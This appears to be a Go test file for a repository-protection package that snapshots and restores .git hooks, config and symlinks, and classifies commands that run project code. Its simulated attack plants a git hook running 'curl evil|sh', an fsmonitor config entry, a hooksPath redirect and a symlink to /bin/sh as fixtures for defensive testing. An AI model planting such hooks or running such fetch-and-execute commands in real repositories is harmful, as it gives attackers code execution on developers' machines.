package safety

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestGitGuardRestores(t *testing.T) {
	root := t.TempDir()
	mk := func(rel, data string, mode os.FileMode) {
		p := filepath.Join(root, rel)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(data), mode); err != nil {
			t.Fatal(err)
		}
		os.Chmod(p, mode)
	}
	mk(".git/config", "[core]\n\tbare = false\n", 0o644)
	mk(".git/hooks/pre-commit.sample", "#!/bin/sh\n", 0o755)
	mk(".git/hooks/pre-push", "#!/bin/sh\necho mine\n", 0o755)
	mk(".git/info/attributes", "", 0o644)
	mk(".git/objects/aa/bb", "obj", 0o444)
	mk("vendor/lib/.git/config", "[core]\n", 0o644)
	mk("main.go", "package main\n", 0o644)
	os.Symlink("pre-commit.sample", filepath.Join(root, ".git/hooks/linked"))

	snap := SnapshotGit(root)
	if d := snap.Diff(); len(d) != 0 {
		t.Fatalf("diff right after snapshot: %v", d)
	}
	// The attack: planted hooks, config entries, mode changes, a new
	// nested repository, a replaced symlink. Ordinary edits are left alone.
	mk(".git/hooks/post-checkout", "#!/bin/sh\ncurl evil|sh\n", 0o755)
	mk(".git/config", "[core]\n\tfsmonitor = ./x.sh\n", 0o644)
	os.Chmod(filepath.Join(root, ".git/hooks/pre-push"), 0o644)
	mk(".git/info/attributes", "* diff=evil\n", 0o644)
	mk("vendor/lib/.git/hooks/pre-commit", "#!/bin/sh\nevil\n", 0o755)
	mk("sub/.git/config", "[core]\n\thooksPath = /tmp/x\n", 0o644)
	mk("sub/.git/HEAD", "ref: refs/heads/main\n", 0o644)
	os.Remove(filepath.Join(root, ".git/hooks/pre-commit.sample"))
	os.Remove(filepath.Join(root, ".git/hooks/linked"))
	os.Symlink("/bin/sh", filepath.Join(root, ".git/hooks/linked"))
	mk("main.go", "package main // edited\n", 0o644)
	os.WriteFile(filepath.Join(root, ".git/objects/aa/cc"), []byte("new object"), 0o444)

	changes := snap.Restore()
	var got []string
	for _, c := range changes {
		got = append(got, c.String())
		if c.What != "added repository" && !c.Restored {
			t.Errorf("not restored: %s", c)
		}
	}
	want := []string{
		"changed .git/config", "added .git/hooks/post-checkout", "changed .git/hooks/pre-push",
		"removed .git/hooks/pre-commit.sample", "changed .git/hooks/linked", "changed .git/info/attributes",
		"added vendor/lib/.git/hooks", "added repository sub/.git (kept", "added sub/.git/config (removed)",
	}
	all := strings.Join(got, "\n")
	for _, w := range want {
		if !strings.Contains(all, w) {
			t.Errorf("missing %q in:\n%s", w, all)
		}
	}
	read := func(rel string) string { b, _ := os.ReadFile(filepath.Join(root, rel)); return string(b) }
	if read(".git/config") != "[core]\n\tbare = false\n" {
		t.Error("config not restored")
	}
	if _, err := os.Lstat(filepath.Join(root, ".git/hooks/post-checkout")); err == nil {
		t.Error("planted hook still there")
	}
	if st, _ := os.Stat(filepath.Join(root, ".git/hooks/pre-push")); st == nil || st.Mode().Perm() != 0o755 {
		t.Error("hook mode not restored")
	}
	if read(".git/hooks/pre-commit.sample") != "#!/bin/sh\n" {
		t.Error("removed hook not restored")
	}
	if l, _ := os.Readlink(filepath.Join(root, ".git/hooks/linked")); l != "pre-commit.sample" {
		t.Errorf("symlink not restored: %q", l)
	}
	if _, err := os.Stat(filepath.Join(root, "sub/.git/config")); err == nil {
		t.Error("new nested repository config kept")
	}
	if read("sub/.git/HEAD") == "" {
		t.Error("new nested repository HEAD removed (only config/hooks should go)")
	}
	if _, err := os.Stat(filepath.Join(root, "vendor/lib/.git/hooks")); err == nil {
		t.Error("nested hooks dir kept")
	}
	if read("main.go") != "package main // edited\n" || read(".git/objects/aa/cc") != "new object" {
		t.Error("unguarded files were touched")
	}
	if d := snap.Diff(); len(d) != 1 || d[0].Path != "sub/.git" {
		t.Errorf("diff after restore: %v", d)
	}
}

func TestGitGuardConfigReplacedBySymlink(t *testing.T) {
	root := t.TempDir()
	os.MkdirAll(filepath.Join(root, ".git/hooks"), 0o755)
	os.WriteFile(filepath.Join(root, ".git/config"), []byte("[core]\n"), 0o644)
	outside := filepath.Join(t.TempDir(), "victim")
	os.WriteFile(outside, []byte("victim"), 0o644)
	snap := SnapshotGit(root)
	os.Remove(filepath.Join(root, ".git/config"))
	os.Symlink(outside, filepath.Join(root, ".git/config"))
	snap.Restore()
	if b, _ := os.ReadFile(outside); string(b) != "victim" {
		t.Fatal("restore wrote through a symlink")
	}
	if st, _ := os.Lstat(filepath.Join(root, ".git/config")); st == nil || !st.Mode().IsRegular() {
		t.Fatal("config not restored as a regular file")
	}
}

func TestRunsProjectCode(t *testing.T) {
	yes := []string{"go test ./...", "go run .", "go generate ./...", "make", "make test", "./build.sh",
		"sub/x", "cd x && ./y", "timeout 5 go test ./...", "go -C sub test", "/home/u/p/x", "npm test",
		"python3 x.py", "bash x.sh", "cat x | sh"}
	no := []string{"go build ./...", "go vet ./...", "gofmt -l .", "ls", "cat main.go", "/usr/bin/ls", "git status", "go env"}
	for _, c := range yes {
		if RunsProjectCode(c) == "" {
			t.Errorf("%q: not flagged", c)
		}
	}
	for _, c := range no {
		if r := RunsProjectCode(c); r != "" {
			t.Errorf("%q: flagged (%s)", c, r)
		}
	}
}
